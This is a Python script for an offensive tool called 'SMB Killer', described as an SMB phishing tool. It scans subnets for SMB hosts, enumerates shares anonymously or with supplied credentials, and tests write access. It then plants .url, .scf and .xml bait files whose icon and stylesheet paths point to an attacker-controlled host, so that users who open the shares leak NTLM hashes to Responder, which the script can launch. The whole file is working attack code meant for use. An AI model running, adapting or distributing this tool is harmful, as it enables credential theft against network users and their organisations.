#!/usr/bin/env python3 

import os
import argparse
import sys
import time
import subprocess
import re
import ipaddress
import socket
import shlex
import threading
from queue import Queue
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import defaultdict
try:
    from colorama import Fore
    RED = Fore.RED
    YELLOW = Fore.YELLOW
    GREEN = Fore.GREEN
    MAGENTA = Fore.MAGENTA
    BLUE = Fore.BLUE
    RESET = Fore.RESET
except ImportError:
    # Fallback if colorama is not available
    try:
        import subprocess
        import sys
        # Try to install colorama silently
        subprocess.check_call([sys.executable, "-m", "pip", "install", "colorama"], 
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        from colorama import Fore
        RED = Fore.RED
        YELLOW = Fore.YELLOW
        GREEN = Fore.GREEN
        MAGENTA = Fore.MAGENTA
        BLUE = Fore.BLUE
        RESET = Fore.RESET
    except Exception:
        # If colorama still fails, use empty strings (no colors)
        RED = YELLOW = GREEN = MAGENTA = BLUE = RESET = ""

print(RED+    r" _____ _____  _____     ________  _________     _   _______ _      _      ___________ ")
print(YELLOW+ r"|  _  |  __ \/  __ \   /  ___|  \/  || ___ \   | | / /_   _| |    | |    |  ___| ___ \\")
print(GREEN+  r"| | | | |  \/| /  \/   \ `--.| .  . || |_/ /   | |/ /  | | | |    | |    | |__ | |_/ /")
print(MAGENTA+r"| | | | | __ | |        `--. \ |\/| || ___ \   |    \  | | | |    | |    |  __||    / ")
print(BLUE+   r"\ \_/ / |_\ \| \__/\   /\__/ / |  | || |_/ /   | |\  \_| |_| |____| |____| |___| |\ \ ")
print(RED+    r" \___/ \____/ \____/   \____/\_|  |_/\____/    \_| \_/\___/\_____/\_____/\____/\_| \_|")
print(YELLOW+ "                                                                                      "+RESET)
                                                                                      
parser = argparse.ArgumentParser(description="SMB Killer - Enhanced SMB Phishing Tool",
formatter_class=argparse.ArgumentDefaultsHelpFormatter)

parser.add_argument("-r", "--RHOST", action="store", help="Target SMB host IP or CIDR range (e.g., 192.168.1.100 or 10.0.0.0/24)")
parser.add_argument("-l", "--LHOST", action="store", help="Attacker host IP for Responder (LHOST)")
parser.add_argument("-d", "--DOMAIN", action="store", help="Domain name (optional)")
parser.add_argument("-i", "--Interface", action="store", help="Network interface for Responder")
parser.add_argument("-a", "--Share", action="store", help="Specific share name (optional, will enumerate if not provided)")
parser.add_argument("-o", "--Other", action="store", help="Subdirectory path within share (optional)")
parser.add_argument("-U", "--Username", action="store", help="Username for authentication (optional, used for enumeration and file upload)")
parser.add_argument("-P", "--Password", action="store", help="Password for authentication (optional, used for enumeration and file upload)")
parser.add_argument("-u", "--url", action="store_true", help="Create and upload URL file")
parser.add_argument("-s", "--scf", action="store_true", help="Create and upload SCF file")
parser.add_argument("-x", "--xml", action="store_true", help="Create and upload XML file")
parser.add_argument("-A", "--All", action="store_true", help="Create and upload all file types (URL, SCF, XML)")
parser.add_argument("--name", action="store", help="Set base name for all files (e.g., '--name @important' creates @important.url, @important.scf, @important.xml)")
parser.add_argument("--url-name", action="store", default="@evil.url", help="Custom name for URL file (default: @evil.url, overrides --name)")
parser.add_argument("--scf-name", action="store", default="@evil.scf", help="Custom name for SCF file (default: @evil.scf, overrides --name)")
parser.add_argument("--xml-name", action="store", default="@evil.xml", help="Custom name for XML file (default: @evil.xml, overrides --name)")
parser.add_argument("--enumerate", action="store_true", help="Enumerate all SMB shares and check write permissions (works with -U/-P for authenticated enumeration)")
parser.add_argument("--no-prompt", action="store_true", help="Skip confirmation prompt when deploying to multiple shares")
parser.add_argument("--threads", action="store", type=int, default=50, help="Number of threads for subnet scanning (default: 50)")
parser.add_argument("--timeout", action="store", type=float, default=1.0, help="Timeout for SMB port check in seconds (default: 1.0)")
args = parser.parse_args()

RHOST = args.RHOST
LHOST = args.LHOST
DOMAIN = args.DOMAIN
INTERFACE = args.Interface
SHARE = args.Share
USERNAME = args.Username
PASSWORD = args.Password
URL = args.url
SCF = args.scf
XML = args.xml
ALL = args.All
OTHER = args.Other
BASE_NAME = args.name
URL_NAME = args.url_name
SCF_NAME = args.scf_name
XML_NAME = args.xml_name
ENUMERATE = args.enumerate
NO_PROMPT = args.no_prompt
THREADS = args.threads
TIMEOUT = args.timeout

# If --name is provided, use it as base for all files (unless individual names are explicitly specified)
if BASE_NAME:
    # Remove extension if user accidentally included it, we'll add our own
    base = BASE_NAME.rstrip('.url').rstrip('.scf').rstrip('.xml')
    # Set file names using base (individual --url-name, --scf-name, --xml-name options override this)
    # Check against defaults to see if user provided individual names
    if URL_NAME == "@evil.url":  # Still using default, so apply --name
        URL_NAME = f"{base}.url"
    if SCF_NAME == "@evil.scf":  # Still using default, so apply --name
        SCF_NAME = f"{base}.scf"
    if XML_NAME == "@evil.xml":  # Still using default, so apply --name
        XML_NAME = f"{base}.xml"

if (SCF == None and URL == None and XML == None and ALL == None):
    print(YELLOW+"What do you want from me!!!"+RESET)
    parser.print_help()
    sys.exit()

if (USERNAME != None and PASSWORD == None):
    print(RED+"Need password if utilizing a username"+RESET)
    sys.exit()

if (RHOST == None):
    print(RED+"RHOST is required!"+RESET)
    parser.print_help()
    sys.exit()

if (LHOST == None):
    print(RED+"LHOST is required!"+RESET)
    parser.print_help()
    sys.exit()

# Parse RHOST to determine if it's a CIDR range or single IP
def parse_target(target):
    """Parse target to determine if it's CIDR or single IP, return list of IPs"""
    try:
        # Try to parse as CIDR
        network = ipaddress.ip_network(target, strict=False)
        if network.num_addresses > 1:
            # It's a subnet, return all host IPs (exclude network/broadcast for /24 and smaller)
            if network.prefixlen >= 24:
                return [str(ip) for ip in network.hosts()]
            else:
                # For larger subnets, return all addresses
                return [str(ip) for ip in network.hosts()]
        else:
            # Single IP
            return [str(network.network_address)]
    except ValueError:
        # Not a CIDR, try as single IP
        try:
            ipaddress.ip_address(target)
            return [target]
        except ValueError:
            print(RED+f"[!] Invalid IP or CIDR format: {target}"+RESET)
            sys.exit(1)

def check_smb_port(host, port=445, timeout=TIMEOUT):
    """Check if SMB port (445) is open on host - optimized for speed"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.settimeout(timeout)
        result = sock.connect_ex((host, port))
        sock.close()
        return result == 0
    except:
        return False

def discover_smb_hosts(ip_list):
    """Discover hosts with SMB port open in the subnet using ThreadPoolExecutor for maximum speed"""
    print(YELLOW+f"\n[*] Scanning {len(ip_list)} host(s) for SMB (port 445) using {THREADS} threads (timeout: {TIMEOUT}s)..."+RESET)
    smb_hosts = []
    lock = threading.Lock()
    checked = 0
    
    def scan_ip(ip):
        """Scan a single IP and return result"""
        nonlocal checked
        is_open = check_smb_port(ip)
        with lock:
            checked += 1
            if is_open:
                print(f"[*] [{checked}/{len(ip_list)}] {ip}... {GREEN}SMB OPEN{RESET}")
            else:
                # Only print every 10th closed port to reduce output spam
                if checked % 10 == 0 or checked == len(ip_list):
                    print(f"[*] [{checked}/{len(ip_list)}] Scanning...", end='\r')
        return (ip, is_open)
    
    # Use ThreadPoolExecutor for better performance and thread management
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        # Submit all tasks
        future_to_ip = {executor.submit(scan_ip, ip): ip for ip in ip_list}
        
        # Collect results as they complete
        for future in as_completed(future_to_ip):
            ip, is_open = future.result()
            if is_open:
                smb_hosts.append(ip)
    
    # Sort IPs for consistent output
    smb_hosts.sort(key=lambda x: tuple(map(int, x.split('.'))))
    
    print(f"\n{GREEN}[+] Found {len(smb_hosts)} host(s) with SMB enabled: {', '.join(smb_hosts) if smb_hosts else 'none'}{RESET}")
    return smb_hosts

def build_smbclient_cmd(host, share, command, use_auth=False):
    """Build smbclient command with optional authentication"""
    if use_auth and USERNAME and PASSWORD:
        # smbclient expects format: USERNAME%PASSWORD or DOMAIN/USERNAME%PASSWORD
        # We need to properly escape special characters for shell
        if DOMAIN:
            # Escape the entire credential string
            cred_string = f"{DOMAIN}/{USERNAME}%{PASSWORD}"
            escaped_cred = shlex.quote(cred_string)
            return f"smbclient //{host}/{share} -U {escaped_cred} -c {shlex.quote(command)}"
        else:
            cred_string = f"{USERNAME}%{PASSWORD}"
            escaped_cred = shlex.quote(cred_string)
            return f"smbclient //{host}/{share} -U {escaped_cred} -c {shlex.quote(command)}"
    else:
        return f'smbclient //{host}/{share} -N -c {shlex.quote(command)}'

def enumerate_shares(host):
    """Enumerate all SMB shares on a specific host (supports authenticated enumeration with -U/-P)"""
    if USERNAME and PASSWORD:
        auth_status = f" (User: {USERNAME})"
    else:
        auth_status = " (anonymous)"
    
    print(YELLOW+f"\n[*] Enumerating SMB shares on {host}{auth_status}..."+RESET)
    
    shares = []
    
    # Build enumeration command
    if USERNAME and PASSWORD:
        # Properly escape credentials for shell
        if DOMAIN:
            cred_string = f"{DOMAIN}/{USERNAME}%{PASSWORD}"
            escaped_cred = shlex.quote(cred_string)
            cmd = f"smbclient -L //{host} -U {escaped_cred}"
        else:
            cred_string = f"{USERNAME}%{PASSWORD}"
            escaped_cred = shlex.quote(cred_string)
            cmd = f"smbclient -L //{host} -U {escaped_cred}"
    else:
        # Try null session first (most common)
        cmd = f'smbclient -L //{host} -N'
    
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        output = result.stdout + result.stderr
        
        # Filter out common error messages that might be mistaken for shares
        error_keywords = ['reconnecting', 'unable', 'do_connect', 'error', 'failed', 'connecting', 
                         'timeout', 'denied', 'access', 'status', 'nt_status']
        
        # Parse shares from output
        # smbclient output format:
        # Sharename      Type      Comment
        # -------        ----      -------
        # ADMIN$         Disk      Remote Admin
        # Common         Disk      
        in_shares_section = False
        for line in output.split('\n'):
            line = line.strip()
            
            # Look for the Sharename header
            if 'Sharename' in line.lower() or (line.startswith('---') and 'Sharename' in output):
                in_shares_section = True
                continue
            
            # Skip separator lines
            if line.startswith('---') or line.startswith('==='):
                continue
            
            # Skip empty lines
            if not line:
                continue
            
            # If we're in shares section, parse the line
            if in_shares_section:
                # Extract share name (first word/column)
                parts = line.split()
                if parts:
                    share_name = parts[0]
                    
                    # Validate it's a real share name
                    # - Should not be an error keyword
                    # - Should not be a header word
                    # - Should be alphanumeric with allowed chars ($, -, _)
                    if (share_name.lower() not in error_keywords and
                        share_name.lower() not in ['sharename', 'type', 'comment', 'disk', 'ipc', 'print'] and
                        re.match(r'^[a-zA-Z0-9_$\-]+$', share_name) and
                        share_name not in shares):
                        shares.append(share_name)
        
        # If no shares found with standard parsing, try alternative method
        if not shares:
            # Look for lines that look like share entries (have "Disk" or "IPC" type indicators)
            for line in output.split('\n'):
                line = line.strip()
                # Skip error messages and headers
                if any(keyword in line.lower() for keyword in error_keywords + ['sharename', 'type', 'comment']):
                    continue
                
                # Look for lines with "Disk" or "IPC" which indicate share entries
                if 'Disk' in line or 'IPC' in line:
                    parts = line.split()
                    for i, part in enumerate(parts):
                        # Share name is usually before "Disk" or "IPC"
                        if part in ['Disk', 'IPC'] and i > 0:
                            share_name = parts[0]
                            if (re.match(r'^[a-zA-Z0-9_$\-]+$', share_name) and
                                share_name.lower() not in error_keywords and
                                share_name not in shares):
                                shares.append(share_name)
        
        # Filter out system shares if desired (optional - comment out if you want them)
        # shares = [s for s in shares if not s.endswith('$') or s in ['C$', 'ADMIN$']]  # Keep only specific admin shares
        
        # Final validation: remove any shares that look like error messages
        valid_shares = []
        for share in shares:
            # Double-check it's not an error message
            share_lower = share.lower()
            if (share_lower not in error_keywords and 
                not any(keyword in share_lower for keyword in ['error', 'failed', 'denied', 'access', 'status']) and
                re.match(r'^[a-zA-Z0-9_$\-]+$', share)):
                valid_shares.append(share)
        
        if valid_shares:
            print(GREEN+f"[+] Found {len(valid_shares)} share(s) on {host}: {', '.join(valid_shares)}"+RESET)
            return valid_shares
        else:
            # If null session failed and we haven't tried other anonymous methods yet, try them
            if not USERNAME and not PASSWORD and result.returncode != 0:
                # Try 'anonymous' username
                print(YELLOW+f"[*] Null session failed, trying 'anonymous' username..."+RESET)
                cmd_anon = f"smbclient -L //{host} -U 'anonymous%'"
                try:
                    result_anon = subprocess.run(cmd_anon, shell=True, capture_output=True, text=True, timeout=30)
                    output_anon = result_anon.stdout + result_anon.stderr
                    
                    # Parse again with anonymous output
                    in_shares_section = False
                    for line in output_anon.split('\n'):
                        line = line.strip()
                        if 'Sharename' in line.lower():
                            in_shares_section = True
                            continue
                        if line.startswith('---') or line.startswith('===') or not line:
                            continue
                        if in_shares_section:
                            parts = line.split()
                            if parts:
                                share_name = parts[0]
                                if (share_name.lower() not in error_keywords and
                                    share_name.lower() not in ['sharename', 'type', 'comment', 'disk', 'ipc', 'print'] and
                                    re.match(r'^[a-zA-Z0-9_$\-]+$', share_name) and
                                    share_name not in valid_shares):
                                    valid_shares.append(share_name)
                    
                    if valid_shares:
                        print(GREEN+f"[+] Found {len(valid_shares)} share(s) on {host} (using anonymous): {', '.join(valid_shares)}"+RESET)
                        return valid_shares
                except:
                    pass
                
                # If anonymous also failed, try empty string username
                if not valid_shares:
                    print(YELLOW+f"[*] Anonymous failed, trying empty username..."+RESET)
                    cmd_empty = f"smbclient -L //{host} -U '%'"
                    try:
                        result_empty = subprocess.run(cmd_empty, shell=True, capture_output=True, text=True, timeout=30)
                        output_empty = result_empty.stdout + result_empty.stderr
                        
                        # Parse again with empty username output
                        in_shares_section = False
                        for line in output_empty.split('\n'):
                            line = line.strip()
                            if 'Sharename' in line.lower():
                                in_shares_section = True
                                continue
                            if line.startswith('---') or line.startswith('===') or not line:
                                continue
                            if in_shares_section:
                                parts = line.split()
                                if parts:
                                    share_name = parts[0]
                                    if (share_name.lower() not in error_keywords and
                                        share_name.lower() not in ['sharename', 'type', 'comment', 'disk', 'ipc', 'print'] and
                                        re.match(r'^[a-zA-Z0-9_$\-]+$', share_name) and
                                        share_name not in valid_shares):
                                        valid_shares.append(share_name)
                        
                        if valid_shares:
                            print(GREEN+f"[+] Found {len(valid_shares)} share(s) on {host} (using empty username): {', '.join(valid_shares)}"+RESET)
                            return valid_shares
                    except:
                        pass
            
            # Debug: show what we got if no shares found
            if result.returncode != 0:
                print(RED+f"[!] Enumeration failed (exit code: {result.returncode})"+RESET)
                if result.stderr:
                    error_msg = result.stderr[:200].strip()
                    print(RED+f"[!] Error: {error_msg}"+RESET)
                    # Check if it's an access denied - suggest using credentials
                    if 'access' in error_msg.lower() or 'denied' in error_msg.lower():
                        print(YELLOW+f"[*] Tip: Try using -U anonymous -P '' or provide credentials with -U and -P"+RESET)
            else:
                # Check if output contains error messages
                output_lower = output.lower()
                if any(keyword in output_lower for keyword in ['reconnecting', 'unable', 'do_connect', 'error']):
                    print(RED+f"[!] Enumeration appears to have failed (error messages detected)"+RESET)
                    print(YELLOW+f"[*] Tip: Try using -U anonymous -P '' or provide credentials with -U and -P"+RESET)
                else:
                    print(RED+f"[!] No shares found on {host} (or unable to parse output)"+RESET)
            return []
    except subprocess.TimeoutExpired:
        print(RED+"[!] Share enumeration timed out"+RESET)
        return []
    except Exception as e:
        print(RED+f"[!] Error enumerating shares: {str(e)}"+RESET)
        return []

def check_write_permission(host, share):
    """Check if we have write permission on a share on a specific host"""
    test_file = ".smb_killer_test_write"
    test_content = "test"
    
    # Create temporary test file
    try:
        with open(test_file, 'w') as f:
            f.write(test_content)
    except:
        pass
    
    # Try to upload test file
    use_auth = (USERNAME and PASSWORD)
    # First try to put the file
    cmd_put = build_smbclient_cmd(host, share, f'put {test_file}', use_auth)
    
    try:
        result = subprocess.run(cmd_put, shell=True, capture_output=True, text=True, timeout=10)
        stdout_lower = result.stdout.lower()
        stderr_lower = result.stderr.lower()
        
        # Check for success indicators
        success_indicators = [
            'putting file' in stdout_lower,
            'putting file' in stderr_lower,
            'sending file' in stdout_lower,
            'sending file' in stderr_lower
        ]
        
        # Check for error indicators
        error_indicators = [
            'nt_status' in stderr_lower,
            'access denied' in stderr_lower,
            'permission denied' in stderr_lower,
            'logon failure' in stderr_lower,
            'invalid' in stderr_lower and 'parameter' in stderr_lower,
            'tree connect failed' in stderr_lower,
            'cannot' in stderr_lower and 'put' in stderr_lower
        ]
        
        # Success criteria: returncode is 0 AND we see success indicators AND no error indicators
        is_success = (result.returncode == 0 and 
                     any(success_indicators) and 
                     not any(error_indicators))
        
        # If upload succeeded, try to delete the test file
        if is_success:
            try:
                cmd_rm = build_smbclient_cmd(host, share, f'rm {test_file}', use_auth)
                subprocess.run(cmd_rm, shell=True, capture_output=True, text=True, timeout=5)
            except:
                pass
        
        # Clean up local test file
        try:
            os.remove(test_file)
        except:
            pass
        
        return is_success
        
    except Exception as e:
        # Clean up local test file
        try:
            os.remove(test_file)
        except:
            pass
        return False

def get_writable_shares(host, shares):
    """Get list of shares with write permissions on a specific host"""
    writable_shares = []
    
    for share in shares:
        print(f"[*] Checking {host}/{share}...", end=' ', flush=True)
        if check_write_permission(host, share):
            print(GREEN+"WRITABLE"+RESET)
            writable_shares.append(share)
        else:
            print(RED+"NOT WRITABLE"+RESET)
    
    return writable_shares

def enumerate_subnet():
    """Enumerate all SMB shares across entire subnet and find writable shares
    Returns: Dictionary {host: [list of writable shares]}"""
    # Parse target to get list of IPs
    target_ips = parse_target(RHOST)
    
    # Discover SMB hosts
    smb_hosts = discover_smb_hosts(target_ips)
    
    if not smb_hosts:
        print(RED+"[!] No SMB-enabled hosts found in the subnet!"+RESET)
        return {}
    
    # Enumerate shares on all hosts and check write permissions
    print(YELLOW+"\n[*] Enumerating shares and checking write permissions across all hosts..."+RESET)
    host_shares_dict = {}  # Dictionary: {host: [list of writable shares]}
    
    for host in smb_hosts:
        shares = enumerate_shares(host)
        if shares:
            writable = get_writable_shares(host, shares)
            if writable:
                host_shares_dict[host] = writable
    
    return host_shares_dict

def display_results_by_ip(host_shares_dict):
    """Display enumeration results grouped by IP address"""
    print(GREEN+f"\n{'='*60}"+RESET)
    print(GREEN+"[+] Enumeration Results (Grouped by IP):"+RESET)
    print(GREEN+f"{'='*60}"+RESET)
    
    for idx, (host, shares) in enumerate(host_shares_dict.items(), 1):
        print(f"\n{BLUE}[{idx}] IP: {host}{RESET}")
        print(f"    Writable shares ({len(shares)}): {', '.join(shares)}")
    
    print()

def select_target_ips(host_shares_dict):
    """Interactive selection of target IPs"""
    if not host_shares_dict:
        return []
    
    host_list = list(host_shares_dict.keys())
    
    print(YELLOW+"\n[?] Select target IP addresses:"+RESET)
    print(f"    Enter IP numbers separated by commas (e.g., 1,3,5)")
    print(f"    Or 'all' to select all IPs")
    print(f"    Or 'none' to cancel")
    
    while True:
        selection = input(f"\n{YELLOW}Selection: {RESET}").strip().lower()
        
        if selection == 'all':
            return host_list
        elif selection == 'none':
            return []
        
        try:
            selected_indices = [int(x.strip()) for x in selection.split(',')]
            selected_hosts = []
            
            for idx in selected_indices:
                if 1 <= idx <= len(host_list):
                    selected_hosts.append(host_list[idx - 1])
                else:
                    print(RED+f"[!] Invalid selection: {idx} (valid range: 1-{len(host_list)})"+RESET)
                    break
            
            if selected_hosts:
                return selected_hosts
        except ValueError:
            print(RED+"[!] Invalid input. Please enter numbers separated by commas, 'all', or 'none'"+RESET)

def select_target_shares(host, available_shares):
    """Interactive selection of target shares for a specific host"""
    if not available_shares:
        return []
    
    print(f"\n{YELLOW}[?] Select shares for {host}:"+RESET)
    print(f"    Available shares: {', '.join(available_shares)}")
    print(f"    Enter share numbers separated by commas (e.g., 1,2,3)")
    print(f"    Or 'all' to select all shares")
    print(f"    Or 'skip' to skip this host")
    
    # Display numbered list
    for idx, share in enumerate(available_shares, 1):
        print(f"    [{idx}] {share}")
    
    while True:
        selection = input(f"\n{YELLOW}Selection for {host}: {RESET}").strip().lower()
        
        if selection == 'all':
            return available_shares
        elif selection == 'skip':
            return []
        
        try:
            selected_indices = [int(x.strip()) for x in selection.split(',')]
            selected_shares = []
            
            for idx in selected_indices:
                if 1 <= idx <= len(available_shares):
                    selected_shares.append(available_shares[idx - 1])
                else:
                    print(RED+f"[!] Invalid selection: {idx} (valid range: 1-{len(available_shares)})"+RESET)
                    break
            
            if selected_shares:
                return selected_shares
        except ValueError:
            print(RED+"[!] Invalid input. Please enter numbers separated by commas, 'all', or 'skip'"+RESET)

def url(filename=URL_NAME):
    """Create URL file"""
    print(YELLOW+f"Making {filename} \n"+RESET)
    f = open(filename, "w")
    template = f"""[InternetShortcut]
URL=whatever
WorkingDirectory=whatever
IconFile=\\\\{LHOST}\\%USERNAME%.icon
IconIndex=1"""
    f.write(template)
    f.close()
    time.sleep(1)
    print(GREEN+f"Created {filename} \n"+RESET)

def scf(filename=SCF_NAME):
    """Create SCF file"""
    print(YELLOW+f"Making {filename} \n"+RESET)
    f = open(filename, "w")
    template = f"""[Shell]
Command=2
IconFile=\\\\{LHOST}\\tools\\nc.ico
[Taskbar]
Command=ToggleDesktop"""
    f.write(template)
    f.close()
    print(GREEN+f"Created {filename} \n"+RESET)
    
def xml(filename=XML_NAME):
    """Create XML file"""
    print(YELLOW+f"Making {filename} \n"+RESET)
    f = open(filename, "w")
    template = f"""<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<?mso-application progid='Word.Document'?>
<?xml-stylesheet type='text/xsl' href='\\\\{LHOST}\\evil.xsl' ?>"""
    f.write(template)
    f.close()
    print(GREEN+f"Created {filename} \n"+RESET)

def upload_file(host, share, filename, subdir=None):
    """Upload a file to SMB share on a specific host"""
    use_auth = (USERNAME and PASSWORD)
    
    if subdir:
        cmd = build_smbclient_cmd(host, share, f'cd {subdir}; put {filename}', use_auth)
    else:
        cmd = build_smbclient_cmd(host, share, f'put {filename}', use_auth)
    
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=15)
        stdout_lower = result.stdout.lower()
        stderr_lower = result.stderr.lower()
        
        # Check for success indicators
        success_indicators = [
            'putting file' in stdout_lower,
            'putting file' in stderr_lower,
            'sending file' in stdout_lower,
            'sending file' in stderr_lower
        ]
        
        # Check for error indicators
        error_indicators = [
            'nt_status' in stderr_lower,
            'access denied' in stderr_lower,
            'permission denied' in stderr_lower,
            'logon failure' in stderr_lower,
            'tree connect failed' in stderr_lower,
            'cannot' in stderr_lower and 'put' in stderr_lower
        ]
        
        # Success criteria: returncode is 0 AND we see success indicators AND no error indicators
        is_success = (result.returncode == 0 and 
                     any(success_indicators) and 
                     not any(error_indicators))
        
        if not is_success and result.stderr:
            # Only show error if it's not already being displayed
            pass  # Error will be shown by caller if needed
        
        return is_success
    except Exception as e:
        return False

def deploy_files_to_share(host, share, files_to_upload, subdir=None):
    """Deploy files to a specific share on a specific host"""
    print(YELLOW+f"\n[*] Deploying files to {host}/{share}"+RESET)
    success_count = 0
    
    for filename in files_to_upload:
        if os.path.exists(filename):
            print(f"[*] Uploading {filename}...", end=' ')
            if upload_file(host, share, filename, subdir):
                print(GREEN+"SUCCESS"+RESET)
                success_count += 1
            else:
                print(RED+"FAILED"+RESET)
        else:
            print(RED+f"[!] File {filename} not found!"+RESET)
    
    return success_count

def start_responder():
    """Start Responder if interface is specified - optimized for SMB phishing"""
    if INTERFACE:
        print(YELLOW+f"\n[*] Responder Configuration for SMB Phishing"+RESET)
        print(GREEN+"[+] SMB server will capture NTLM hashes when malicious files are accessed."+RESET)
        print()
        print(YELLOW+"[!] IMPORTANT: The database lock errors you're seeing are harmless."+RESET)
        print(YELLOW+"[!] They occur because MDNS poisoning generates too many database writes."+RESET)
        print(YELLOW+"[!] SMB hash capture will still work - watch for [SMB] messages in the output."+RESET)
        print()
        print(YELLOW+"[?] Options:"+RESET)
        print("    1. Run Responder manually in a separate terminal (RECOMMENDED)")
        print("    2. Continue with auto-start (will show errors but still works)")
        print()
        
        choice = input(f"{YELLOW}Start Responder automatically? (y/n, default=n): {RESET}").strip().lower()
        
        if choice == 'y':
            # Basic Responder command - SMB server is ON by default
            cmd = f"sudo responder -I {INTERFACE} -wv"
            
            print()
            print(YELLOW+f"[*] Starting Responder on interface {INTERFACE}..."+RESET)
            print(YELLOW+"[!] You'll see database lock errors - these are harmless, SMB still works!"+RESET)
            print(YELLOW+"[!] Press Ctrl+C to stop Responder when done."+RESET)
            print()
            
            try:
                os.system(cmd)
            except KeyboardInterrupt:
                print(YELLOW+"\n[!] Responder stopped by user"+RESET)
            except Exception as e:
                print(RED+f"[!] Failed to start Responder: {str(e)}"+RESET)
        else:
            print()
            print(GREEN+"[+] Skipping auto-start. Run Responder manually:"+RESET)
            print(f"    {YELLOW}sudo responder -I {INTERFACE} -wv{RESET}")
            print()
            print(YELLOW+"[!] IMPORTANT: Database lock errors are HARMLESS - SMB still works!"+RESET)
            print(YELLOW+"[!] They occur because MDNS/LLMNR generates too many database writes."+RESET)
            print()
            print(YELLOW+"[!] To reduce noise, disable MDNS/LLMNR in Responder config:"+RESET)
            print("    1. Edit: sudo nano /usr/share/responder/Responder.conf")
            print("    2. Set: MDNS = Off")
            print("    3. Set: LLMNR = Off") 
            print("    4. Set: NBT-NS = Off")
            print("    5. Restart Responder: sudo responder -I eth0 -wv")
            print()
            print(YELLOW+"[!] Note: Even with errors, SMB hash capture works - watch for [SMB] messages!"+RESET)
            print()

# Main execution
if __name__ == "__main__":
    # Determine which files to create
    files_to_create = []
    files_to_upload = []
    
    if ALL:
        files_to_create = [('url', URL_NAME), ('scf', SCF_NAME), ('xml', XML_NAME)]
        files_to_upload = [URL_NAME, SCF_NAME, XML_NAME]
    else:
        if URL:
            files_to_create.append(('url', URL_NAME))
            files_to_upload.append(URL_NAME)
        if SCF:
            files_to_create.append(('scf', SCF_NAME))
            files_to_upload.append(SCF_NAME)
        if XML:
            files_to_create.append(('xml', XML_NAME))
            files_to_upload.append(XML_NAME)
    
    # Create the files
    for file_type, filename in files_to_create:
        if file_type == 'url':
            url(filename)
        elif file_type == 'scf':
            scf(filename)
        elif file_type == 'xml':
            xml(filename)
    
    # Check if RHOST is a subnet (CIDR) or single IP
    is_subnet = '/' in RHOST
    target_deployments = []  # List of (host, share) tuples
    
    if is_subnet:
        # Subnet scanning mode
        print(BLUE+f"\n[*] Subnet mode detected: {RHOST}"+RESET)
        if ENUMERATE or SHARE is None:
            # Enumerate across entire subnet
            host_shares_dict = enumerate_subnet()
            
            if host_shares_dict:
                # Display results grouped by IP
                display_results_by_ip(host_shares_dict)
                
                if NO_PROMPT:
                    # Auto-select all IPs and all shares
                    for host, shares in host_shares_dict.items():
                        for share in shares:
                            target_deployments.append((host, share))
                else:
                    # Interactive selection
                    selected_ips = select_target_ips(host_shares_dict)
                    
                    if not selected_ips:
                        print(YELLOW+"[!] No IPs selected. Deployment cancelled."+RESET)
                        sys.exit()
                    
                    # For each selected IP, ask which shares to target
                    for host in selected_ips:
                        available_shares = host_shares_dict[host]
                        selected_shares = select_target_shares(host, available_shares)
                        
                        for share in selected_shares:
                            target_deployments.append((host, share))
                    
                    if not target_deployments:
                        print(YELLOW+"[!] No shares selected. Deployment cancelled."+RESET)
                        sys.exit()
            else:
                print(RED+"[!] No writable shares found across the subnet!"+RESET)
                sys.exit()
        else:
            # Specific share specified, but need to find it across subnet
            print(YELLOW+f"[*] Searching for share '{SHARE}' across subnet..."+RESET)
            target_ips = parse_target(RHOST)
            smb_hosts = discover_smb_hosts(target_ips)
            
            for host in smb_hosts:
                shares = enumerate_shares(host)
                if SHARE in shares:
                    if check_write_permission(host, SHARE):
                        target_deployments.append((host, SHARE))
                        print(GREEN+f"[+] Found writable share {host}/{SHARE}"+RESET)
    else:
        # Single IP mode
        print(BLUE+f"\n[*] Single host mode: {RHOST}"+RESET)
        if ENUMERATE or SHARE is None:
            # Enumerate shares on single host
            all_shares = enumerate_shares(RHOST)
            if all_shares:
                print(YELLOW+"\n[*] Checking write permissions on shares..."+RESET)
                writable_shares = get_writable_shares(RHOST, all_shares)
                if writable_shares:
                    print(GREEN+f"\n[+] Found {len(writable_shares)} writable share(s) on {RHOST}:"+RESET)
                    for idx, share in enumerate(writable_shares, 1):
                        print(f"    [{idx}] {share}")
                    
                    if NO_PROMPT:
                        # Auto-select all shares
                        for share in writable_shares:
                            target_deployments.append((RHOST, share))
                    else:
                        # Interactive share selection
                        selected_shares = select_target_shares(RHOST, writable_shares)
                        
                        if not selected_shares:
                            print(YELLOW+"[!] No shares selected. Deployment cancelled."+RESET)
                            sys.exit()
                        
                        for share in selected_shares:
                            target_deployments.append((RHOST, share))
                else:
                    print(RED+"[!] No writable shares found!"+RESET)
                    sys.exit()
            else:
                print(RED+"[!] No shares found or enumeration failed!"+RESET)
                if SHARE:
                    print(YELLOW+f"[*] Falling back to specified share: {SHARE}"+RESET)
                    target_deployments.append((RHOST, SHARE))
                else:
                    sys.exit()
        else:
            # Use specified share on single host
            target_deployments.append((RHOST, SHARE))
    
    # Show deployment summary
    if target_deployments:
        print(GREEN+f"\n{'='*60}"+RESET)
        print(GREEN+"[+] Deployment Summary:"+RESET)
        print(GREEN+f"{'='*60}"+RESET)
        print(f"Files to deploy: {', '.join(files_to_upload)}")
        print(f"Total targets: {len(target_deployments)} share(s) across {len(set(h for h, s in target_deployments))} host(s)")
        print(f"\nTarget locations:")
        
        # Group by host for display
        host_groups = defaultdict(list)
        for host, share in target_deployments:
            host_groups[host].append(share)
        
        for host, shares in host_groups.items():
            print(f"  {host}: {', '.join(shares)}")
        
        if not NO_PROMPT:
            confirm = input(f"\n{YELLOW}[?] Proceed with deployment? (y/n): {RESET}")
            if confirm.lower() != 'y':
                print(YELLOW+"[!] Deployment cancelled by user"+RESET)
                sys.exit()
    
    # Deploy files to all target (host, share) combinations
    total_success = 0
    for host, share in target_deployments:
        success = deploy_files_to_share(host, share, files_to_upload, OTHER)
        total_success += success
        print()
    
